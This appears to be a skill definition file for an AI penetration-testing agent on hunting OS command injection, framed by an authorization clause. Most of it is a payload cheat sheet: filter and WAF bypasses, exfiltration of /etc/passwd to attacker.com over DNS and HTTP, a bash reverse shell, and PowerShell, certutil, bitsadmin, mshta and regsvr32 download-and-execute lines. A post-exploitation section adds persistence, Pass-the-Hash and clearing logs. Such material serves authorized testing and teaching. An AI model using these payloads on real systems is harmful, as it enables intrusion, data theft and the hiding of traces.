---
id: "web-cmd"
name: "Command Injection Hunting"
version: "1.0.0"
class_id: "cmd"
category: "web"
tier: "production"
status: "active"
author: "human"
created: "2026-12-03"
updated: "2026-12-04"
references: []
---

# Skill: Command Injection Hunting

**Purpose:** Identify and analyze OS command injection vulnerabilities in authorized applications. Focus on command injection via user input, blind/time-based exploitation, WAF bypass, filter evasion, and RCE via command injection.

**Trigger conditions:** Application endpoints accepting user input that may be passed to system shells (ping, traceroute, nslookup, dig, whois, convert, ffmpeg, ImageMagick, PDF generators, backup utilities, import/export, scheduled tasks, webhooks).

**Required inputs:** Target application, command injection endpoints, payloads for various shells (bash, sh, cmd.exe, powershell), blind/time-based payloads, WAF bypass techniques.

**Preconditions and authorization constraints:** Must have explicit authorization for the engagement scope. No command injection testing outside authorized scope. Do not execute destructive commands (rm, format, shutdown). Use safe payloads (sleep, ping, nslookup, id, whoami). Clean up any test artifacts.

## Research Foundation

This skill integrates research from:
- **HTB Academy** — Module 10: Command Injections (Injection contexts, blind/time-based, WAF bypass, filter evasion, RCE)
- **PortSwigger** — OS Command Injection labs (Basic, Blind, Time-based, WAF bypass, Filter evasion)
- **OWASP** — Command Injection Testing (WSTG-INPV-13), CWE-78
- **PayloadsAllTheThings** — Command Injection payloads
- **Research** — "Command Injection in Modern Applications", "WAF Bypass Techniques"

---

## Methodology

### Phase 1: Discovery & Input Mapping

1. **Enumerate command injection endpoints:**
   - **Network utilities:** `/ping`, `/traceroute`, `/nslookup`, `/dig`, `/whois`, `/nmap`
   - **File operations:** `/convert`, `/resize`, `/thumbnail`, `/compress`, `/extract`, `/backup`
   - **Media processing:** `/ffmpeg`, `/imagemagick`, `/ghostscript`, `/pdf-generator`
   - **System admin:** `/restart`, `/reload`, `/status`, `/exec`, `/shell`, `/cmd`
   - **Import/Export:** CSV import, XML import, backup restore, migration
   - **Webhooks/Callbacks:** User-supplied URLs, commands, scripts
   - **Scheduled tasks:** Cron job parameters, job names, scripts

2. **Identify injection contexts:**
   - **Direct:** `system("ping " . $_GET['ip'])`
   - **Exec family:** `exec()`, `shell_exec()`, `passthru()`, `popen()`, `proc_open()`
   - **Backticks:** `` `ping $ip` ``
   - **Language-specific:** Python `os.system()`, `subprocess`, Node `child_process`, Java `Runtime.exec()`, Go `exec.Command()`, .NET `Process.Start()`
   - **Template engines:** SSTI → RCE (see SSTI skill)
   - **Deserialization:** Insecure deserialization → RCE (see Deserialization skill)

3. **Map input parameters:**
   - Query params: `?ip=`, `?host=`, `?domain=`, `?file=`, `?path=`, `?cmd=`
   - POST body: `{"ip": "..."}`, `{"host": "..."}`, `{"command": "..."}`
   - Headers: `X-Forwarded-For`, `User-Agent`, `Referer`, `X-Custom-Command`
   - Cookies: `session`, `preferences`, `tracking`
   - File upload: Filename, metadata, content

### Phase 2: Injection Testing & Filter Analysis

1. **Basic Injection Tests (Linux/Unix):**
   | Separator | Payload | Description |
   |---|---|---|
   | Semicolon | `; id` | Command separator |
   | Ampersand | `& id` | Background execution |
   | Double ampersand | `&& id` | Conditional AND |
   | Double pipe | `\|\| id` | Conditional OR |
   | Newline | `%0a id` | Line feed |
   | Carriage return | `%0d id` | Carriage return |
   | Subshell | `$(id)` | Command substitution |
   | Backticks | `` `id` `` | Command substitution |

2. **Basic Injection Tests (Windows):**
   | Separator | Payload | Description |
   |---|---|---|
   | Ampersand | `& whoami` | Command separator |
   | Double ampersand | `&& whoami` | Conditional AND |
   | Double pipe | `\|\| whoami` | Conditional OR |
   | Caret/newline | `^ whoami` | Line continuation |
   | Subshell | `%COMMAND%` | Variable expansion |
   | FOR loop | `for /f %i in ('whoami') do @echo %i` | Command output capture |

3. **Blind Command Injection (No Output):**
   | Technique | Payload | Detection |
   |---|---|---|
   | **Time-based (Linux)** | `; sleep 10` | Response delay ~10s |
   | **Time-based (Windows)** | `& timeout /t 10` | Response delay ~10s |
   | **Time-based (cross-platform)** | `; ping -c 10 127.0.0.1` | Response delay ~10s |
   | **OOB DNS (Linux)** | `; nslookup attacker.com` | DNS query to attacker |
   | **OOB DNS (Windows)** | `& nslookup attacker.com` | DNS query to attacker |
   | **OOB HTTP (Linux)** | `; curl attacker.com` | HTTP request to attacker |
   | **OOB HTTP (Windows)** | `& powershell -c "iwr attacker.com"` | HTTP request to attacker |

4. **Output-based Blind (Linux):**
   | Technique | Payload | Description |
   |---|---|---|
   | **Command sub** | `$(id > /tmp/out)` | Write output to file |
   | **Tee** | `; id | tee /tmp/out` | Write and display |
   | **Redirection** | `; id > /dev/tcp/attacker.com/4444` | Network exfil |
   | **Base64** | `; id | base64 | curl -d @- attacker.com` | Encoded exfil |

5. **Filter Evasion / WAF Bypass (Linux):**
   | Filter | Bypass | Payload |
   |---|---|---|
   | Space blocked | `${IFS}` | `;${IFS}id` |
   | Space blocked | `$IFS` | `;$IFSid` |
   | Space blocked | `<` | `;cat</etc/passwd` |
   | Space blocked | `{cmd,arg}` | `;{cat,/etc/passwd}` |
   | Semicolon blocked | Newline | `%0aid` |
   | Semicolon blocked | `&&` | `&&id` |
   | Semicolon blocked | `\|\|` | `\|\|id` |
   | `cat` blocked | `tac` | `;tac /etc/passwd` |
   | `cat` blocked | `less`/`more` | `;less /etc/passwd` |
   | `cat` blocked | `head`/`tail` | `;head -n 50 /etc/passwd` |
   | `cat` blocked | `sed`/`awk` | `;sed -n '1,50p' /etc/passwd` |
   | `ls` blocked | `echo *` | `;echo *` |
   | `id` blocked | `whoami` | `;whoami` |
   | `id` blocked | `w` | `;w` |
   | `bash` blocked | `sh` | `;sh -c 'id'` |
   | `bash` blocked | `zsh` | `;zsh -c 'id'` |
   | Parens blocked | `${var}` | `;${IFS}cat${IFS}/etc/passwd` |
   | Backticks blocked | `$()` | `;$(id)` |
   | `$()` blocked | Backticks | `` `id` `` |
   | Commands blocked | Base64 | `;echo aWQ= | base64 -d | sh` |
   | Commands blocked | Hex | `;echo 6964 | xxd -r -p | sh` |
   | Case sensitive | Case variation | `;Id`, `;ID`, `;iD` |

6. **Filter Evasion / WAF Bypass (Windows):**
   | Filter | Bypass | Payload |
   |---|---|---|
   | Space blocked | `^` | `^whoami` |
   | Space blocked | `%COMMAND%` | `%COMSPEC%` |
   | Ampersand blocked | Newline | `%0awhoami` |
   | Ampersand blocked | `&&` | `&&whoami` |
   | `whoami` blocked | `echo %USERNAME%` | `&echo %USERNAME%` |
   | `cmd` blocked | `powershell` | `&powershell -c whoami` |
   | `powershell` blocked | `certutil` | `&certutil -decode -` |
   | `powershell` blocked | `bitsadmin` | `&bitsadmin /transfer job /download /priority normal attacker.com/file` |

### Phase 3: Exploitation Strategy Selection

| Context | Primary Technique | Advanced |
|---|---|---|
| **Output visible** | Direct injection `; id` | Command chaining, subshells |
| **Blind (time)** | `sleep 10` / `timeout 10` | OOB DNS/HTTP exfiltration |
| **Blind (OOB)** | `nslookup attacker.com` | Data exfil via DNS subdomains |
| **WAF protected** | `${IFS}`, `$()`, base64, hex | Polyglot payloads, encoding chains |
| **Restricted chars** | `{cat,/etc/passwd}`, `<` | Variable expansion, wildcards |
| **Windows target** | `& whoami`, `powershell` | `certutil`, `bitsadmin`, `mshta` |

#### Technique-Specific Procedures:

**A. Direct Command Injection (Output Visible)**
1. **Identify injectable parameter:** Test `;id`, `&&id`, `|id`
2. **Enumerate OS:** `;uname -a` (Linux), `&ver` (Windows)
3. **Read files:** `;cat /etc/passwd`, `&type C:\Windows\System32\drivers\etc\hosts`
4. **List directory:** `;ls -la`, `&dir`
5. **Get shell:** `;bash -i >& /dev/tcp/attacker.com/4444 0>&1` (Linux), `&powershell -c "iex(iwr attacker.com/shell.ps1)"` (Windows)

**B. Blind Time-Based Injection**
1. **Test delay:** `;sleep 5` → observe 5s delay
2. **Confirm blind:** `;sleep 10` → observe 10s delay
3. **Extract data (boolean):** `;if [ $(id -u) -eq 0 ]; then sleep 10; fi` → delay if root
4. **Extract data (time):** `;char=$(cat /etc/passwd | cut -c1); if [ "$char" = "r" ]; then sleep 5; fi`

**C. OOB DNS Exfiltration**
1. **Setup:** Control authoritative DNS for `attacker.com` (or use interactsh, burp collaborator)
2. **Exfiltrate:** `;hostname | xargs -I{} nslookup {}.attacker.com`
3. **Multi-label:** `;cat /etc/passwd | base64 | xargs -I{} nslookup {}.attacker.com`
4. **Tool:** `interactsh-client`, `dnscat2`, `iodine`

**D. OOB HTTP Exfiltration**
1. **Setup:** HTTP listener on attacker.com
2. **Exfiltrate (Linux):** `;curl -d "$(id)" attacker.com/collect`
3. **Exfiltrate (Windows):** `&powershell -c "iwr -Method POST -Body $(whoami) attacker.com/collect"`
4. **File upload:** `;curl -F "file=@/etc/passwd" attacker.com/upload`

**E. Filter Evasion - Restricted Characters**
1. **No spaces:** `;{cat,/etc/passwd}` (bash), `;cat${IFS}/etc/passwd`
2. **No semicolon:** `$(id)`, `` `id` ``, `&&id`, `\|\|id`
3. **No parens:** `${var}`, `$@`, `$*`
4. **No slashes:** `cat${IFS}etc${IFS}passwd`, `cat<</etc/passwd`
5. **Command not found:** `echo${IFS}Y2F0IC9ldGMvcGFzc3dk|base64${IFS}-d|sh`

**F. Windows-Specific RCE**
1. **PowerShell:** `&powershell -c "iex(iwr attacker.com/shell.ps1)"`
2. **PowerShell encoded:** `&powershell -e <base64>`
3. **certutil:** `&certutil -urlcache -split -f attacker.com/shell.exe shell.exe & shell.exe`
4. **bitsadmin:** `&bitsadmin /transfer job /download /priority normal attacker.com/shell.exe %TEMP%\shell.exe & %TEMP%\shell.exe`
5. **mshta:** `&mshta attacker.com/shell.hta`
6. **regsvr32:** `&regsvr32 /s /n /u /i:attacker.com/shell.sct scrobj.dll`
7. **rundll32:** `&rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:attacker.com/shell.sct")`

### Phase 4: Post-Exploitation

1. **Stabilize shell:** `python3 -c 'import pty; pty.spawn("/bin/bash")'` (Linux)
2. **Privilege escalation:** `sudo -l`, `LinPEAS`, `WinPEAS`, kernel exploits
3. **Persistence:** Cron, systemd, registry, startup folder, scheduled tasks
4. **Lateral movement:** SSH keys, RDP, WMI, SMB, Pass-the-Hash
5. **Data exfiltration:** Database dump, file archive, config theft
6. **Cleanup:** Remove shells, clear logs, restore timestamps

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Direct Injection | `id` / `whoami` output in response |
| Blind Time-Based | Measurable delay matching payload |
| OOB DNS | DNS query received on attacker domain |
| OOB HTTP | HTTP request received on attacker server |
| Filter Evasion | Blocked payload succeeds via bypass |
| Windows RCE | PowerShell/certutil/bitsadmin executes |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Command rejected | Input validation working |
| Output sanitized | No command execution |
| Error on invalid input | Expected behavior |
| Delay from server load | Not injection (verify with control) |
| DNS query from legit feature | Feature uses DNS (verify) |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| Command Injection → RCE | `; bash -i` | Reverse shell | Server compromise |
| Command Injection → PrivEsc | `sudo -l` | Kernel exploit | Root/SYSTEM |
| Command Injection → Lateral | SSH keys | Pivot to internal | Network compromise |
| Command Injection → Data | `mysqldump` | Exfil via DNS/HTTP | Data breach |
| SSTI → Command Injection | Template → RCE | Same as above | Server compromise |
| Deserialization → Command Injection | Gadget chain → RCE | Same as above | Server compromise |

---

## Evidence Requirements

- Request/response pairs with injection payload
- Command output (redacted)
- Time delay measurements
- OOB DNS/HTTP logs
- Filter bypass technique used
- Shell access evidence (screenshot, command output)
- Reproduction steps

---

## Failure Modes

- No user input in system commands (use APIs, libraries)
- Allowlist validation (only predefined commands/arguments)
- Proper escaping (`escapeshellarg()`, `escapeshellcmd()`, `shlex.quote()`)
- Disable dangerous functions (`exec`, `system`, `passthru`, `shell_exec`, `popen`, `proc_open`)
- Sandbox/container isolation (no shell access)
- WAF with command injection rules
- Runtime protection (RASP, SELinux, AppArmor)
- Principle of least privilege (app user, not root)

---

## References and Provenance

- **Primary:** HTB Academy — Module 10: Command Injections
- **Primary:** PortSwigger OS Command Injection labs — https://portswigger.net/web-security/os-command-injection
- **Secondary:** OWASP Command Injection Testing — https://owasp.org/www-project-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/13-Testing_for_Command_Injection
- **Reference:** CWE-78: Improper Neutralization of Special Elements used in an OS Command
- **Reference:** PayloadsAllTheThings Command Injection — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- **Reference:** "Command Injection in Modern Applications"

---

## Related Skills & Capabilities

- `skills/web/rce/` — RCE via other vectors
- `skills/web/ssti/` — SSTI → Command Injection
- `skills/web/deser/` — Deserialization → Command Injection
- `skills/web/ssrf/` — SSRF → Command Injection (internal services)
- `capabilities/recon/command-injection-surface/` — Command injection surface discovery

---

## Tests and Acceptance Criteria

- System can describe command injection hunting purpose
- System can enumerate injection payloads per OS/filter
- System can construct blind time-based and OOB payloads
- System can identify filter evasion techniques
- System enforces safety constraints (scope, no destructive commands)

## Purpose & Scope

Identify and analyze OS command injection vulnerabilities in authorized applications. Focus on command injection via user input, blind/time-based exploitation, WAF bypass, filter evasion, and RCE via command injection.

## Trigger Conditions

Application endpoints accepting user input that may be passed to system shells (ping, traceroute, nslookup, dig, whois, convert, ffmpeg, ImageMagick, PDF generators, backup utilities, import/export, scheduled tasks, webhooks).

## Prerequisites & Inputs

Target application, command injection endpoints, payloads for various shells (bash, sh, cmd.exe, powershell), blind/time-based payloads, WAF bypass techniques.

## Authorization Requirements

Must have explicit authorization for the engagement scope. No command injection testing outside authorized scope. Do not execute destructive commands (rm, format, shutdown). Use safe payloads (sleep, ping, nslookup, id, whoami). Clean up any test artifacts.

## Tool Requirements

Use the tools named in **Methodology**. Record the exact tool, version and invocation in the evidence bundle.

## Evidence Collection

- Request/response pairs with injection payload
- Command output (redacted)
- Time delay measurements
- OOB DNS/HTTP logs
- Filter bypass technique used
- Shell access evidence (screenshot, command output)
- Reproduction steps

---

## Validation & False-Positive Rejection

| Test | Pass Criteria |
|---|---|
| Direct Injection | `id` / `whoami` output in response |
| Blind Time-Based | Measurable delay matching payload |
| OOB DNS | DNS query received on attacker domain |
| OOB HTTP | HTTP request received on attacker server |
| Filter Evasion | Blocked payload succeeds via bypass |
| Windows RCE | PowerShell/certutil/bitsadmin executes |

---

| Scenario | Not a Vulnerability |
|---|---|
| Command rejected | Input validation working |
| Output sanitized | No command execution |
| Error on invalid input | Expected behavior |
| Delay from server load | Not injection (verify with control) |
| DNS query from legit feature | Feature uses DNS (verify) |

---

## Output Format

Emit a structured finding: title, class_id, target, endpoint, severity, hypothesis, reproduction steps, evidence ids and impact.

## Failure & Stop Conditions

- No user input in system commands (use APIs, libraries)
- Allowlist validation (only predefined commands/arguments)
- Proper escaping (`escapeshellarg()`, `escapeshellcmd()`, `shlex.quote()`)
- Disable dangerous functions (`exec`, `system`, `passthru`, `shell_exec`, `popen`, `proc_open`)
- Sandbox/container isolation (no shell access)
- WAF with command injection rules
- Runtime protection (RASP, SELinux, AppArmor)
- Principle of least privilege (app user, not root)

---

## References & Provenance

- **Primary:** HTB Academy — Module 10: Command Injections
- **Primary:** PortSwigger OS Command Injection labs — https://portswigger.net/web-security/os-command-injection
- **Secondary:** OWASP Command Injection Testing — https://owasp.org/www-project-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/13-Testing_for_Command_Injection
- **Reference:** CWE-78: Improper Neutralization of Special Elements used in an OS Command
- **Reference:** PayloadsAllTheThings Command Injection — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection
- **Reference:** "Command Injection in Modern Applications"

---

## Version History

- 1.0.0 (2026-12-04): normalised to the V3 skill contract; content unchanged.
